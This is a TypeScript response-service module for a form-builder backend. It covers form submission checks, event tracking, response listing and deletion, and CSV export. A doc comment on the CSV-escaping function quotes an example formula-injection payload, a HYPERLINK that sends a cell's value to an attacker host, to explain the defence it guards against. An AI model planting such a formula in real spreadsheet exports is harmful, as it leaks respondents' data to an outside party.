import { db, eq, asc, desc, count, inArray } from "@repo/database";
import {
  formsTable,
  formFieldsTable,
  responsesTable,
  answersTable,
  formEventsTable,
  type AnswerValue,
} from "@repo/database/schema";
import { buildFormZod, type FieldDefinition } from "@repo/forms";
import { verifyPassword as verifyPasswordHash } from "../lib/crypto";
import { NotFoundError, ForbiddenError, ValidationError } from "../lib/errors";
import { assertFormOwner } from "../form/ownership";
import { toFieldDTO } from "../form/model";

function formatAnswerForCsv(value: unknown): string {
  if (value == null) return "";
  if (Array.isArray(value)) return value.join("; ");
  if (typeof value === "boolean") return value ? "Yes" : "No";
  return String(value);
}

/**
 * Quote a CSV cell. Doubles internal quotes (RFC 4180) and prefixes values
 * that Excel/Google Sheets would interpret as a formula with a single quote
 * to neutralize CSV-injection. Without this, a respondent answer of
 * `=HYPERLINK("https://evil.example/?leak=" & A1, "Click")` would execute
 * the moment the creator opens the export.
 */
function csvCell(value: string): string {
  const FORMULA_TRIGGERS = ["=", "+", "-", "@", "\t", "\r"];
  const guarded = value.length && FORMULA_TRIGGERS.includes(value[0] ?? "") ? `'${value}` : value;
  return `"${guarded.replace(/"/g, '""')}"`;
}

// Submissions completed faster than this are treated as bots.
const MIN_FILL_MS = 1500;

// CSV export pagination. CSV_BATCH_SIZE bounds memory per page; the buffered
// export refuses to grow past BUFFERED_EXPORT_MAX_ROWS so a single tRPC
// response can't OOM the API. The streamed download tolerates much more —
// MAX_EXPORT_ROWS is the global ceiling we'll refuse to emit even when
// streaming, large enough to cover normal use without becoming a DoS target.
const CSV_BATCH_SIZE = 1000;
const BUFFERED_EXPORT_MAX_ROWS = 10_000;
const MAX_EXPORT_ROWS = 1_000_000;

interface SubmitInput {
  slug: string;
  answers: Record<string, unknown>;
  respondentEmail?: string;
  password?: string;
  honeypot?: string;
  durationMs?: number;
}
interface SubmitMeta {
  ipHash: string;
  userAgent: string | null;
}

class ResponseService {
  async submit(
    input: SubmitInput,
    meta: SubmitMeta,
  ): Promise<{ id: string; closeMessage: string | null; redirectUrl: string | null }> {
    // 1) Honeypot — a hidden field that only bots fill in.
    if (input.honeypot && input.honeypot.trim() !== "") {
      throw new ValidationError("Submission rejected.");
    }

    const form = (
      await db.select().from(formsTable).where(eq(formsTable.slug, input.slug)).limit(1)
    )[0];
    if (!form || form.archivedAt || form.visibility === "UNPUBLISHED") {
      throw new NotFoundError("Form not found.");
    }

    // 2) Password gate.
    if (form.passwordHash) {
      const ok = input.password
        ? await verifyPasswordHash(input.password, form.passwordHash)
        : false;
      if (!ok) throw new ForbiddenError("This form is password protected.");
    }

    const settings = form.settings ?? {};

    // 3) Response cap.
    if (settings.maxResponses) {
      const c = await db
        .select({ c: count() })
        .from(responsesTable)
        .where(eq(responsesTable.formId, form.id));
      if (Number(c[0]?.c ?? 0) >= settings.maxResponses) {
        throw new ValidationError("This form is no longer accepting responses.");
      }
    }

    // 4) Minimum fill time.
    if (input.durationMs != null && input.durationMs < MIN_FILL_MS) {
      throw new ValidationError("Submission rejected.");
    }

    // 5) Dynamic validation against the form's own field definitions.
    const fieldRows = await db
      .select()
      .from(formFieldsTable)
      .where(eq(formFieldsTable.formId, form.id))
      .orderBy(asc(formFieldsTable.position));
    const fields = fieldRows.map(toFieldDTO) as FieldDefinition[];
    const parsed = buildFormZod(fields, input.answers).safeParse(input.answers);
    if (!parsed.success) {
      throw new ValidationError("Some answers are invalid.");
    }
    const validated = parsed.data as Record<string, unknown>;

    // 6) Persist response + answers + funnel event atomically.
    const responseId = await db.transaction(async (tx) => {
      const resp = (
        await tx
          .insert(responsesTable)
          .values({
            formId: form.id,
            respondentEmail: input.respondentEmail ?? null,
            metadata: {
              ipHash: meta.ipHash,
              userAgent: meta.userAgent ?? undefined,
              durationMs: input.durationMs,
            },
            completedAt: new Date(),
          })
          .returning({ id: responsesTable.id })
      )[0];
      if (!resp) throw new Error("Failed to record response");

      const answerRows = fieldRows
        .filter((f) => validated[f.id] !== undefined)
        .map((f) => ({
          responseId: resp.id,
          fieldId: f.id,
          value: validated[f.id] as AnswerValue,
        }));
      if (answerRows.length) await tx.insert(answersTable).values(answerRows);

      await tx.insert(formEventsTable).values({ formId: form.id, type: "SUBMIT", ipHash: meta.ipHash });
      return resp.id;
    });

    return {
      id: responseId,
      closeMessage: settings.closeMessage ?? null,
      redirectUrl: settings.redirectUrl ? settings.redirectUrl : null,
    };
  }

  async trackEvent(
    slug: string,
    type: "VIEW" | "START",
    ipHash: string,
  ): Promise<{ success: boolean }> {
    const form = (
      await db
        .select({
          id: formsTable.id,
          visibility: formsTable.visibility,
          archivedAt: formsTable.archivedAt,
        })
        .from(formsTable)
        .where(eq(formsTable.slug, slug))
        .limit(1)
    )[0];
    if (!form || form.archivedAt || form.visibility === "UNPUBLISHED") {
      return { success: false };
    }
    await db.insert(formEventsTable).values({ formId: form.id, type, ipHash });
    return { success: true };
  }

  // ── Creator-side response management ──────────────────────────────────────
  async listResponses(userId: string, formId: string, page: number, pageSize: number) {
    await assertFormOwner(userId, formId);
    const columns = await db
      .select({ id: formFieldsTable.id, label: formFieldsTable.label, type: formFieldsTable.type })
      .from(formFieldsTable)
      .where(eq(formFieldsTable.formId, formId))
      .orderBy(asc(formFieldsTable.position));

    const totalRow = await db
      .select({ c: count() })
      .from(responsesTable)
      .where(eq(responsesTable.formId, formId));
    const total = Number(totalRow[0]?.c ?? 0);

    const rows = await db
      .select({
        id: responsesTable.id,
        submittedAt: responsesTable.submittedAt,
        respondentEmail: responsesTable.respondentEmail,
      })
      .from(responsesTable)
      .where(eq(responsesTable.formId, formId))
      .orderBy(desc(responsesTable.submittedAt))
      .limit(pageSize)
      .offset((page - 1) * pageSize);

    const answersByResponse = new Map<string, Record<string, unknown>>();
    const ids = rows.map((r) => r.id);
    if (ids.length) {
      const ans = await db
        .select({
          responseId: answersTable.responseId,
          fieldId: answersTable.fieldId,
          value: answersTable.value,
        })
        .from(answersTable)
        .where(inArray(answersTable.responseId, ids));
      for (const a of ans) {
        const m = answersByResponse.get(a.responseId) ?? {};
        m[a.fieldId] = a.value;
        answersByResponse.set(a.responseId, m);
      }
    }

    return {
      items: rows.map((r) => ({
        id: r.id,
        submittedAt: r.submittedAt.toISOString(),
        respondentEmail: r.respondentEmail ?? null,
        answers: answersByResponse.get(r.id) ?? {},
      })),
      columns,
      total,
      page,
      pageSize,
    };
  }

  async deleteResponse(userId: string, responseId: string): Promise<{ success: boolean }> {
    const resp = (
      await db
        .select({ formId: responsesTable.formId })
        .from(responsesTable)
        .where(eq(responsesTable.id, responseId))
        .limit(1)
    )[0];
    if (!resp) throw new NotFoundError("Response not found.");
    await assertFormOwner(userId, resp.formId);
    await db.delete(responsesTable).where(eq(responsesTable.id, responseId));
    return { success: true };
  }

  /**
   * Buffered CSV export. Kept for backward compatibility (and the small-form
   * happy path), but bounded so a viral form can't OOM the API. Anything past
   * the limit must use `streamCsv` via the raw HTTP route.
   */
  async exportCsv(userId: string, formId: string): Promise<{ filename: string; content: string }> {
    const form = await assertFormOwner(userId, formId);
    const chunks: string[] = [];
    let rowCount = 0;
    for await (const chunk of this.csvChunks(formId)) {
      chunks.push(chunk);
      // Cheap upper bound — counting newlines is enough to refuse pathological
      // exports without measuring real memory. The streaming route has no cap
      // beyond MAX_EXPORT_ROWS.
      rowCount += (chunk.match(/\n/g) ?? []).length;
      if (rowCount > BUFFERED_EXPORT_MAX_ROWS) {
        throw new ValidationError(
          `This export exceeds ${BUFFERED_EXPORT_MAX_ROWS} rows. Use the streamed download instead.`,
        );
      }
    }
    return { filename: `${form.slug}-responses.csv`, content: chunks.join("") };
  }

  /**
   * Streaming CSV export. Yields CSV-encoded chunks (header first, then
   * batches of response rows) without holding the full result set in memory.
   * Caller is responsible for authorization — use `assertFormOwner` upstream.
   * Pages through responses in batches of CSV_BATCH_SIZE.
   */
  async *streamCsv(formId: string): AsyncGenerator<string, void, unknown> {
    let rowsEmitted = 0;
    for await (const chunk of this.csvChunks(formId)) {
      yield chunk;
      rowsEmitted += (chunk.match(/\n/g) ?? []).length;
      if (rowsEmitted >= MAX_EXPORT_ROWS) return;
    }
  }

  /**
   * Underlying chunked generator: emits the header, then iterates responses
   * page-by-page so neither the response list nor the answers join is ever
   * fully materialized. Each batch is a single CSV string ready to write to
   * the response stream.
   */
  private async *csvChunks(formId: string): AsyncGenerator<string, void, unknown> {
    const columns = await db
      .select({ id: formFieldsTable.id, label: formFieldsTable.label })
      .from(formFieldsTable)
      .where(eq(formFieldsTable.formId, formId))
      .orderBy(asc(formFieldsTable.position));

    // Header.
    const header = ["Submitted at", "Email", ...columns.map((c) => c.label)];
    yield `${header.map(csvCell).join(",")}\n`;

    let offset = 0;
    while (true) {
      const batch = await db
        .select({
          id: responsesTable.id,
          submittedAt: responsesTable.submittedAt,
          respondentEmail: responsesTable.respondentEmail,
        })
        .from(responsesTable)
        .where(eq(responsesTable.formId, formId))
        .orderBy(desc(responsesTable.submittedAt))
        .limit(CSV_BATCH_SIZE)
        .offset(offset);
      if (batch.length === 0) return;

      const ids = batch.map((r) => r.id);
      const ans = await db
        .select({
          responseId: answersTable.responseId,
          fieldId: answersTable.fieldId,
          value: answersTable.value,
        })
        .from(answersTable)
        .where(inArray(answersTable.responseId, ids));
      const byResponse = new Map<string, Record<string, unknown>>();
      for (const a of ans) {
        const m = byResponse.get(a.responseId) ?? {};
        m[a.fieldId] = a.value;
        byResponse.set(a.responseId, m);
      }

      // Build the batch's rows as a single string so we hand the underlying
      // socket one large write per page rather than one per row.
      const lines: string[] = [];
      for (const r of batch) {
        const m = byResponse.get(r.id) ?? {};
        const row = [
          r.submittedAt.toISOString(),
          r.respondentEmail ?? "",
          ...columns.map((c) => formatAnswerForCsv(m[c.id])),
        ];
        lines.push(row.map(csvCell).join(","));
      }
      yield `${lines.join("\n")}\n`;

      if (batch.length < CSV_BATCH_SIZE) return;
      offset += CSV_BATCH_SIZE;
    }
  }

  /** Resolve the form's owner-facing slug for filename generation. */
  async getOwnedFormSlug(userId: string, formId: string): Promise<string> {
    const form = await assertFormOwner(userId, formId);
    return form.slug;
  }
}

export default ResponseService;
